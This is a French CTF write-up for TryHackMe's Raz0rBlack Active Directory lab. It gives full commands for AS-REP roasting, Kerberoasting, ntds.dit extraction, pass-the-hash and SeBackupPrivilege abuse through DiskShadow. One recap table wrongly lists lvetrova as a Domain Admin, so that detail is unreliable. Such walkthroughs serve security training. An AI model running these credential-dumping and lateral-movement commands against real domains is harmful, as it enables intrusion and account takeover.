# Raz0rBlack — TryHackMe Writeup (avec BloodHound)

**Plateforme :** TryHackMe  
**Room :** [Raz0rBlack](https://tryhackme.com/room/raz0rblack)  
**Difficulté :** Hard  
**OS :** Windows (Active Directory — Domain Controller)  
**Domaine :** `raz0rblack.thm` / DC : `HAVEN-DC`  
**Tags :** `NFS` `Kerberos` `ASREPRoast` `Kerberoasting` `BloodHound` `SharpHound` `SMB` `SeBackupPrivilege` `DiskShadow` `ntds.dit` `Pass-the-Hash` `Evil-WinRM`

---

## Kill Chain

| Etape | Technique | Outil |
|---|---|---|
| Recon | Nmap + NFS | `nmap`, `showmount` |
| Enum utilisateurs | XLSX via NFS | `mount`, `ADGenerator.py` |
| Validation users | Kerberos pre-auth | `kerbrute` |
| ASREPRoasting | Hash TGT twilliams | `GetNPUsers.py` + `hashcat -m 18200` |
| Pivot SMB | Reset password sbradley | `smbpasswd` |
| Extraction ntds.dit | ZIP chiffre dans share trash | `fcrackzip` + `secretsdump.py` |
| Pass-the-Hash | WinRM en lvetrova | `evil-winrm` |
| **BloodHound** | Cartographie AD + attack paths | `SharpHound` + `BloodHound` |
| Kerberoasting | Hash TGS xyan1d3 (Backup Operators) | `GetUserSPNs.py` + `hashcat -m 13100` |
| PrivEsc | SeBackupPrivilege + DiskShadow | `diskshadow`, `robocopy` |
| Root | Dump ntds.dit + hash Admin | `secretsdump.py`, `evil-winrm` |

---

## Phase 1 — Reconnaissance (Nmap)

```bash
export IP=<TARGET_IP>
echo "$IP raz0rblack.thm" >> /etc/hosts
nmap -sV -sC -p- -T4 $IP
```

**Ports cles :**
- `88` Kerberos
- `111 / 2049` RPCbind / NFS (point d entree)
- `139 / 445` SMB
- `389 / 636` LDAP
- `3389` RDP (revele `raz0rblack.thm` + `HAVEN-DC`)
- `5985` WinRM

---

## Phase 2 — NFS + Construction wordlist

```bash
sudo showmount -e $IP
# /users (everyone)

mkdir /tmp/nfs_mount
sudo mount -t nfs $IP:/users /tmp/nfs_mount
ls -la /tmp/nfs_mount
# employee_status.xlsx  <- liste des employes
# sbradley.txt          <- FLAG #1
```

Extraire les noms depuis le XLSX, puis generer les usernames AD :

```bash
python3 /opt/generate-ad-username/ADGenerator.py noms.txt > users.txt
# Convention : [1ere_lettre_prenom][nom] -> twilliams, lvetrova, sbradley, xyan1d3...
```

---

## Phase 3 — ASREPRoasting (twilliams)

```bash
# Validation des usernames via Kerberos
kerbrute userenum --dc $IP -d raz0rblack.thm users.txt

# ASREPRoast : twilliams a DONT_REQUIRE_PREAUTH
impacket-GetNPUsers raz0rblack.thm/ -usersfile users.txt -dc-ip $IP -no-pass -request -outputfile asrep_hashes.txt

# Crack
hashcat -a 0 -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

> Mot de passe twilliams : `roastpotatoes`

---

## Phase 4 — SMB + Pivot sbradley + ntds.dit

```bash
# sbradley doit changer son mdp (STATUS_PASSWORD_MUST_CHANGE)
crackmapexec smb $IP -u twilliams -p roastpotatoes --rid-brute
smbpasswd -r $IP -U sbradley
# Ancien: roastpotatoes | Nouveau: [au choix]

# Acces au share trash
smbclient //$IP/trash -U sbradley
# > get experiment_gone_wrong.zip
# > get sbradley.txt
# > get chat_log_20210222143423.txt

# Cracker le ZIP
fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt experiment_gone_wrong.zip
unzip experiment_gone_wrong.zip
# -> ntds.dit + system.hive

# Extraire les hashes
impacket-secretsdump -system system.hive -ntds ntds.dit LOCAL -outputfile domain_hashes
cat domain_hashes.ntds | cut -d ':' -f 4 > userhashes.txt

# Trouver le hash de lvetrova
crackmapexec smb $IP -u lvetrova -H userhashes.txt
# [+] raz0rblack.thm\lvetrova : f220d3988deb[REDACTED]
```

---

## Phase 5 — BloodHound : Cartographie AD

Une fois connecte avec `lvetrova` via Pass-the-Hash, lancer **SharpHound** pour cartographier l AD.

### Connexion WinRM (Pass-the-Hash)

```bash
evil-winrm -u lvetrova -H f220d3988deb[REDACTED] -i $IP
```

### Upload et execution de SharpHound

```powershell
# Uploader SharpHound sur la cible
upload /opt/SharpHound.ps1
# OU utiliser le binaire
upload /opt/SharpHound.exe

# Methode PowerShell
. ./SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -Domain raz0rblack.thm -ZipFileName bloodhound_data.zip

# Methode binaire (recommandee)
./SharpHound.exe --CollectionMethods All --Domain raz0rblack.thm --ZipFileName bloodhound_data.zip

# Telecharger le zip resultant
download bloodhound_data.zip
```

### Lancement de BloodHound sur Kali

```bash
# Lancer Neo4j
sudo neo4j start
# Ouvrir BloodHound
bloodhound &
# Connexion : http://localhost:7474 (neo4j / neo4j, changer le mdp)
# Dans BloodHound : Upload Data -> selectionner bloodhound_data.zip
```

### Requetes BloodHound cles pour cette machine

Dans l interface BloodHound, executer ces requetes pre-buildees :

| Requete | Ce qu on decouvre |
|---|---|
| `Find all Domain Admins` | Administrator dans le groupe Domain Admins |
| `Find Shortest Paths to Domain Admins` | Chemin via xyan1d3 -> Backup Operators |
| `Find Kerberoastable Users` | **xyan1d3** a un SPN -> Kerberoastable |
| `Find AS-REP Roastable Users` | twilliams (deja cracke) |
| `Shortest Path from Owned Principals` | Marquer lvetrova comme owned -> voir le chemin vers DA |

### Ce que BloodHound revele sur Raz0rBlack

```
lvetrova (owned)
    |
    +--> GetUserSPNs -> xyan1d3 (SPN -> Kerberoastable)
                            |
                            +--> Membre de : Backup Operators
                                                    |
                                                    +--> SeBackupPrivilege
                                                                |
                                                                +--> DiskShadow -> ntds.dit
                                                                                        |
                                                                                        +--> Hash Administrator
                                                                                                    |
                                                                                                    +--> DOMAIN ADMIN
```

> BloodHound identifie clairement que `xyan1d3` est Kerberoastable ET membre de **Backup Operators**,
> ce qui est le chemin privilege escalation vers Domain Admin.

### Requete Cypher personnalisee (Backup Operators)

```cypher
MATCH (u:User)-[:MemberOf*1..]->(g:Group)
WHERE g.name =~ '(?i)backup.*'
RETURN u.name, g.name
```

Coller cette requete dans l onglet **Raw Query** de BloodHound pour lister tous les membres des groupes Backup.

---

## Phase 6 — Kerberoasting (xyan1d3)

BloodHound a confirme que `xyan1d3` est Kerberoastable. On procede :

```bash
# Recuperer le TGS hash de xyan1d3
impacket-GetUserSPNs raz0rblack.thm/lvetrova -hashes :<HASH_LVETROVA> -dc-ip $IP -request

# Crack du hash Kerberoast
hashcat -a 0 -m 13100 tgs_xyan1d3.txt /usr/share/wordlists/rockyou.txt
```

### Connexion WinRM + Flags via PSCredential

```bash
evil-winrm -u xyan1d3 -p <password_cracke> -i $IP
```

```powershell
# Flag lvetrova
$cred = Import-CliXml -Path C:\Users\lvetrova\Desktop\lvetrova.xml
$cred.GetNetworkCredential().Password

# Flag xyan1d3
$cred = Import-CliXml -Path .\xyan1d3.xml
$cred.GetNetworkCredential().Password
```

---

## Phase 7 — PrivEsc : SeBackupPrivilege + DiskShadow

> BloodHound a confirme que xyan1d3 est dans **Backup Operators** -> SeBackupPrivilege + SeRestorePrivilege.

### Creer le script DiskShadow (sur Kali)

```bash
cat > viper.dsh << 'EOF'
set context persistent nowriters
add volume c: alias viper
create
expose %viper% x:
EOF

# OBLIGATOIRE : convertir en format Windows
unix2dos viper.dsh
```

### Execution (via evil-winrm en xyan1d3)

```powershell
# Creer le repertoire de travail
mkdir C:\Temp
cd C:\Temp

# Uploader et executer DiskShadow
upload viper.dsh
diskshadow /s viper.dsh
# Le volume C: est maintenant accessible en x:

# Copier ntds.dit depuis le shadow copy
robocopy /b x:\windows\ntds . ntds.dit

# Sauvegarder la ruche SYSTEM
reg save hklm\system C:\Temp\system

# Recuperer les fichiers
download ntds.dit
download system
```

### Extraire le hash Administrator

```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:<HASH_ADMIN>:::
```

---

## Phase 8 — Domain Admin (Pass-the-Hash)

```bash
evil-winrm -u administrator -H <HASH_ADMIN> -i $IP
```

### Flag root.xml (encode en Hex)

```powershell
type C:\Users\Administrator\Desktop\root.xml
# Contenu encode en HEX -> decoder avec CyberChef (From Hex)
```

### Flag Tyson (twilliams)

```powershell
type "C:\Users\twilliams\Desktop\definitely_[...redacted...]_not_a_flag.exe"
# Flag en clair dans le .exe
```

### Top Secret

```powershell
ls "C:\Program Files\Top Secret"
download top_secret.png
# Reponse : commande pour quitter VIM -> :wq! ou equivalent
```

---

## Methode Alternative SeBackupPrivilege (si DiskShadow bloque)

```powershell
upload SeBackupPrivilegeUtils.dll
upload SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
Copy-FileSeBackupPrivilege x:\windows\ntds\ntds.dit C:\Temp\ntds.dit -Overwrite
```

---

## Recap BloodHound — Noeuds importants

| Noeud BloodHound | Groupe | Privilege |
|---|---|---|
| `TWILLIAMS` | Domain Users | ASREPRoastable (no preauth) |
| `LVETROVA` | Domain Admins (AD admin) | Pass-the-Hash |
| `XYAN1D3` | Backup Operators | Kerberoastable + SeBackupPrivilege |
| `ADMINISTRATOR` | Domain Admins | Cible finale |

---

## Recap des Flags

| Utilisateur | Methode |
|---|---|
| `sbradley` | NFS direct (`sbradley.txt`) |
| `twilliams` | .exe dans le desktop (acces admin) |
| `lvetrova` | PSCredential XML (evil-winrm xyan1d3) |
| `xyan1d3` | PSCredential XML (evil-winrm xyan1d3) |
| `Administrator` | root.xml decode Hex (DiskShadow + ntds.dit) |
| Top Secret | top_secret.png -> quitter VIM |

---

## References

- https://infosecwriteups.com/thm-raz0rblack-b368631c38a5
- https://viperone.gitbook.io/pentest-everything/writeups/tryhackme/windows/razorblack
- https://systemweakness.com/raz0rblack-tryhackme-walkthrough-75a810dc0641
- https://www.linkedin.com/posts/smoothment_hacking-notescybersecurityctftryhackme-activity-7377057922268291074-Hq9h
- https://medium.com/r3d-buck3t/windows-privesc-with-sebackupprivilege-65d2cd1eb960

---

*Writeup genere le 05/05/2026*
